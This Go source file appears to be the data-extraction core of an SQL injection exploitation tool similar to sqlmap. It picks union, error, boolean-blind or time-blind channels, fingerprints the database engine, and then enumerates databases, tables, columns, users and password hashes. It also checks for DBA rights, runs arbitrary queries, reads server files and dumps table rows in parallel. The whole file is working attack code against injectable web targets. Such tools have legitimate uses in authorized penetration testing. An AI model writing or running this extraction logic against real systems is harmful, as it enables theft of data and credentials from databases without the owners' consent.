package dump

import (
	"errors"
	"strconv"
	"strings"
	"sync"

	"github.com/fecailabs/seep/internal/payload"
)

var (
	ErrNoOracle  = errors.New("no usable extraction channel established")
	ErrUnknownDB = errors.New("database engine could not be fingerprinted")
)

type Info struct {
	Engine      string `json:"engine"`
	Strategy    string `json:"strategy"`
	Version     string `json:"version,omitempty"`
	CurrentDB   string `json:"current_db,omitempty"`
	CurrentUser string `json:"current_user,omitempty"`
	Hostname    string `json:"hostname,omitempty"`
}

type Column struct {
	Name string `json:"name"`
	Type string `json:"type"`
}

type Table struct {
	Database string     `json:"database"`
	Name     string     `json:"name"`
	Columns  []Column   `json:"columns,omitempty"`
	Rows     [][]string `json:"rows,omitempty"`
	Header   []string   `json:"header,omitempty"`
	Count    int        `json:"count"`
}

func Setup(point Point, hint, channel string, seconds, workers int) (*Session, error) {
	session := &Session{
		point:   point,
		base:    point.Base(),
		seconds: seconds,
		workers: workers,
		mark:    payload.Marker(),
	}
	session.errMark = session.mark[3:7]

	booleanOK := session.calibrate()

	if booleanOK {
		session.fingerprintBlind()
	}
	if session.dialect.Name == "" && hint != "" {
		if resolved, ok := dialectByName(hint); ok {
			session.dialect = resolved
		}
	}

	switch channel {
	case "union":
		if session.establishUnion() {
			session.strategy = stratUnion
			if session.dialect.Name == "" && !session.fingerprintUnion() {
				return nil, ErrUnknownDB
			}
			return session, nil
		}
		return nil, ErrNoOracle
	case "error":
		if session.dialect.Name == "" {
			return nil, ErrUnknownDB
		}
		if session.establishError() {
			session.strategy = stratError
			return session, nil
		}
		return nil, ErrNoOracle
	case "boolean":
		if booleanOK && session.dialect.Name != "" {
			session.strategy = stratBoolean
			return session, nil
		}
		return nil, ErrNoOracle
	case "time":
		if session.dialect.Name != "" && session.dialect.HasTime && session.timeCalibrate() {
			session.strategy = stratTime
			return session, nil
		}
		return nil, ErrNoOracle
	}

	if session.establishUnion() {
		session.strategy = stratUnion
		if session.dialect.Name == "" && !session.fingerprintUnion() {
			return nil, ErrUnknownDB
		}
		return session, nil
	}
	if session.dialect.Name == "" {
		if booleanOK {
			return nil, ErrUnknownDB
		}
		return nil, ErrNoOracle
	}
	if session.establishError() {
		session.strategy = stratError
		return session, nil
	}
	if booleanOK {
		session.strategy = stratBoolean
		return session, nil
	}
	if session.dialect.HasTime && session.timeCalibrate() {
		session.strategy = stratTime
		return session, nil
	}
	return nil, ErrNoOracle
}

type Actions struct {
	Banner      bool
	CurrentDB   bool
	CurrentUser bool
	Databases   bool
	Tables      bool
	Columns     bool
	Dump        bool
	DumpAll     bool
	Users       bool
	Passwords   bool
	IsDBA       bool
	System      bool
	SQLQuery    string
	FileRead    string
	DB          string
	Table       string
	Cols        []string
	Start       int
	Limit       int
}

type Result struct {
	Info       *Info    `json:"info,omitempty"`
	DBA        string   `json:"dba,omitempty"`
	Databases  []string `json:"databases,omitempty"`
	Database   string   `json:"database,omitempty"`
	Tables     []string `json:"tables,omitempty"`
	Columns    []Column `json:"columns,omitempty"`
	Dump       *Table   `json:"dump,omitempty"`
	Dumps      []Table  `json:"dumps,omitempty"`
	Users      []string `json:"users,omitempty"`
	Passwords  []string `json:"passwords,omitempty"`
	Query      string   `json:"query,omitempty"`
	QueryValue string   `json:"query_value,omitempty"`
	File       string   `json:"file,omitempty"`
	FileData   string   `json:"file_data,omitempty"`
	Errors     []string `json:"errors,omitempty"`
}

func (s *Session) filterSystem(names []string, includeSystem bool) []string {
	if includeSystem {
		return names
	}
	blocked := systemSchemas(s.dialect.Name)
	var out []string
	for _, name := range names {
		lower := strings.ToLower(strings.TrimSpace(name))
		if blocked[lower] || strings.HasPrefix(lower, "sqlite_") {
			continue
		}
		out = append(out, name)
	}
	return out
}

func systemSchemas(engine string) map[string]bool {
	var names []string
	switch engine {
	case "MySQL":
		names = []string{"information_schema", "mysql", "performance_schema", "sys"}
	case "PostgreSQL":
		names = []string{"template0", "template1", "pg_catalog", "information_schema"}
	case "Microsoft SQL Server":
		names = []string{"master", "model", "msdb", "tempdb"}
	case "Oracle":
		names = []string{"sys", "system", "outln", "xdb", "ctxsys", "mdsys", "dbsnmp", "appqossys", "gsmadmin_internal", "ordsys", "lbacsys", "wmsys"}
	}
	blocked := make(map[string]bool, len(names))
	for _, name := range names {
		blocked[name] = true
	}
	return blocked
}

func (s *Session) resolveDB(given string) string {
	if given != "" {
		return given
	}
	switch s.dialect.Scope {
	case scopePublic:
		return "public"
	case scopeUser:
		if value, ok := s.Fetch(s.dialect.CurrentUser); ok {
			return clean(value)
		}
		return ""
	default:
		return s.CurrentDB()
	}
}

func (s *Session) Run(actions Actions) Result {
	var result Result
	if actions.Banner {
		info := s.Banner()
		result.Info = &info
	} else if actions.CurrentDB || actions.CurrentUser {
		info := Info{Engine: s.Engine(), Strategy: s.Strategy()}
		if actions.CurrentDB {
			if value, ok := s.Fetch(s.dialect.CurrentDB); ok {
				info.CurrentDB = clean(value)
			}
		}
		if actions.CurrentUser {
			if value, ok := s.Fetch(s.dialect.CurrentUser); ok {
				info.CurrentUser = clean(value)
			}
		}
		result.Info = &info
	}
	if actions.IsDBA {
		result.DBA = s.DBA()
	}
	if actions.Databases {
		result.Databases = s.filterSystem(s.Databases(), actions.System)
		if len(result.Databases) == 0 {
			result.Errors = append(result.Errors, "no databases enumerated")
		}
	}
	if actions.Users {
		result.Users = s.UsersList()
		if len(result.Users) == 0 {
			result.Errors = append(result.Errors, "no database users enumerated")
		}
	}
	if actions.Passwords {
		result.Passwords = s.PasswordsList()
		if len(result.Passwords) == 0 {
			result.Errors = append(result.Errors, "no password hashes enumerated")
		}
	}
	if actions.Tables {
		db := s.resolveDB(actions.DB)
		result.Database = db
		result.Tables = s.filterSystem(s.Tables(db), actions.System)
		if len(result.Tables) == 0 {
			result.Errors = append(result.Errors, "no tables enumerated for "+db)
		}
	}
	if actions.Columns {
		db := s.resolveDB(actions.DB)
		result.Database = db
		if actions.Table == "" {
			result.Errors = append(result.Errors, "columns requires a table (-T)")
		} else {
			result.Columns = s.Columns(db, actions.Table)
			if len(result.Columns) == 0 {
				result.Errors = append(result.Errors, "no columns enumerated for "+actions.Table)
			}
		}
	}
	if actions.Dump {
		db := s.resolveDB(actions.DB)
		result.Database = db
		if actions.Table == "" {
			result.Errors = append(result.Errors, "dump requires a table (-T)")
		} else {
			table, err := s.DumpTable(db, actions.Table, actions.Cols, actions.Start, actions.Limit)
			if err != nil {
				result.Errors = append(result.Errors, err.Error())
			} else {
				result.Dump = &table
			}
		}
	}
	if actions.DumpAll {
		db := s.resolveDB(actions.DB)
		result.Database = db
		names := s.filterSystem(s.Tables(db), actions.System)
		if len(names) == 0 {
			result.Errors = append(result.Errors, "no tables to dump for "+db)
		}
		for _, name := range names {
			table, err := s.DumpTable(db, name, nil, actions.Start, actions.Limit)
			if err != nil {
				result.Errors = append(result.Errors, name+": "+err.Error())
				continue
			}
			result.Dumps = append(result.Dumps, table)
		}
	}
	if actions.SQLQuery != "" {
		result.Query = actions.SQLQuery
		if value, ok := s.Fetch(actions.SQLQuery); ok {
			result.QueryValue = clean(value)
		} else {
			result.Errors = append(result.Errors, "query returned no value")
		}
	}
	if actions.FileRead != "" {
		result.File = actions.FileRead
		if value, ok := s.FileRead(actions.FileRead); ok {
			result.FileData = value
		} else {
			result.Errors = append(result.Errors, "file could not be read (missing privilege or unsupported engine)")
		}
	}
	return result
}

func (s *Session) DBA() string {
	if s.dialect.IsDBA == "" {
		return "unknown"
	}
	value, ok := s.Fetch(s.dialect.IsDBA)
	if !ok {
		return "no"
	}
	value = strings.ToLower(clean(value))
	switch {
	case strings.Contains(value, "true") || value == "1":
		return "yes"
	case strings.Contains(value, "false") || value == "0":
		return "no"
	default:
		return "unknown"
	}
}

func (s *Session) UsersList() []string {
	if s.dialect.Users == nil {
		return nil
	}
	value, ok := s.Fetch(s.dialect.Users())
	if !ok {
		return nil
	}
	return lines(value)
}

func (s *Session) PasswordsList() []string {
	if s.dialect.Passwords == nil {
		return nil
	}
	value, ok := s.Fetch(s.dialect.Passwords())
	if !ok {
		return nil
	}
	return lines(value)
}

func (s *Session) FileRead(path string) (string, bool) {
	if s.dialect.ReadFile == nil {
		return "", false
	}
	return s.Fetch(s.dialect.ReadFile(path))
}

func (s *Session) Engine() string {
	if s.dialect.Name == "" {
		return "unknown"
	}
	return s.dialect.Name
}

func (s *Session) Strategy() string {
	switch s.strategy {
	case stratUnion:
		return "union"
	case stratError:
		return "error"
	case stratTime:
		return "time-blind"
	default:
		return "boolean-blind"
	}
}

func (s *Session) Banner() Info {
	info := Info{Engine: s.Engine(), Strategy: s.Strategy()}
	if value, ok := s.Fetch(s.dialect.Version); ok {
		info.Version = clean(value)
	}
	if s.dialect.CurrentDB != "" {
		if value, ok := s.Fetch(s.dialect.CurrentDB); ok {
			info.CurrentDB = clean(value)
		}
	}
	if s.dialect.CurrentUser != "" {
		if value, ok := s.Fetch(s.dialect.CurrentUser); ok {
			info.CurrentUser = clean(value)
		}
	}
	if s.dialect.Hostname != "" {
		if value, ok := s.Fetch(s.dialect.Hostname); ok {
			info.Hostname = clean(value)
		}
	}
	return info
}

func (s *Session) CurrentDB() string {
	if value, ok := s.Fetch(s.dialect.CurrentDB); ok {
		return clean(value)
	}
	return ""
}

func (s *Session) Databases() []string {
	value, ok := s.Fetch(s.dialect.Databases())
	if !ok {
		return nil
	}
	return lines(value)
}

func (s *Session) Tables(db string) []string {
	value, ok := s.Fetch(s.dialect.Tables(db))
	if !ok {
		return nil
	}
	return lines(value)
}

func (s *Session) Columns(db, table string) []Column {
	value, ok := s.Fetch(s.dialect.Columns(db, table))
	if !ok {
		return nil
	}
	var out []Column
	for _, line := range lines(value) {
		name, kind, _ := strings.Cut(line, "|")
		out = append(out, Column{Name: strings.TrimSpace(name), Type: strings.TrimSpace(kind)})
	}
	return out
}

func (s *Session) Count(db, table string) int {
	value, ok := s.Fetch(s.dialect.Count(db, table))
	if !ok {
		return -1
	}
	number, err := strconv.Atoi(strings.TrimSpace(clean(value)))
	if err != nil {
		return -1
	}
	return number
}

func (s *Session) DumpTable(db, table string, columns []string, start, limit int) (Table, error) {
	result := Table{Database: db, Name: table}
	if len(columns) == 0 {
		for _, column := range s.Columns(db, table) {
			columns = append(columns, column.Name)
		}
	}
	if len(columns) == 0 {
		return result, errors.New("no columns resolved for table")
	}
	result.Header = columns
	total := s.Count(db, table)
	if total < 0 {
		return result, errors.New("row count could not be read")
	}
	result.Count = total
	if start < 0 {
		start = 0
	}
	want := total - start
	if limit > 0 && limit < want {
		want = limit
	}
	if want < 0 {
		want = 0
	}

	rows := make([][]string, want)
	if s.strategy == stratUnion || s.strategy == stratError {
		workers := s.workers
		if workers < 1 {
			workers = 1
		}
		semaphore := make(chan struct{}, workers)
		var group sync.WaitGroup
		for index := 0; index < want; index++ {
			group.Add(1)
			semaphore <- struct{}{}
			go func(position int) {
				defer group.Done()
				defer func() { <-semaphore }()
				rows[position] = s.row(db, table, columns, start+position)
			}(index)
		}
		group.Wait()
	} else {
		for index := 0; index < want; index++ {
			rows[index] = s.row(db, table, columns, start+index)
		}
	}
	result.Rows = rows
	return result, nil
}

func (s *Session) row(db, table string, columns []string, offset int) []string {
	value, ok := s.Fetch(s.dialect.Row(db, table, columns, offset))
	if !ok {
		return blankRow(len(columns))
	}
	fields := strings.Split(value, "|")
	cells := make([]string, len(columns))
	for index := range cells {
		if index < len(fields) {
			cells[index] = clean(fields[index])
		}
	}
	return cells
}

func (s *Session) fingerprintUnion() bool {
	for _, candidate := range dialects() {
		s.dialect = candidate
		if value, ok := s.fetchUnion(candidate.Version); ok && looksVersion(value) {
			return true
		}
	}
	s.dialect = Dialect{}
	return false
}

func (s *Session) timeCalibrate() bool {
	previous := s.strategy
	s.strategy = stratTime
	defer func() { s.strategy = previous }()
	for _, prefix := range payload.Prefixes() {
		for _, comment := range payload.Comments() {
			s.prefix = prefix
			s.comment = comment
			if s.truth("1=1") && !s.truth("1=2") {
				return true
			}
		}
	}
	s.prefix = ""
	s.comment = ""
	return false
}

func blankRow(size int) []string {
	out := make([]string, size)
	return out
}

func clean(value string) string {
	return strings.TrimRight(value, "\x00")
}

func lines(value string) []string {
	var out []string
	for _, line := range strings.Split(value, "\n") {
		trimmed := strings.Trim(line, "\r\x00")
		if trimmed != "" {
			out = append(out, trimmed)
		}
	}
	return out
}

func looksVersion(value string) bool {
	value = clean(value)
	runes := []rune(value)
	if len(runes) < 2 {
		return false
	}
	printable := 0
	for _, char := range runes {
		if char >= 32 && char < 127 {
			printable++
		}
	}
	return printable*5 >= len(runes)*3
}
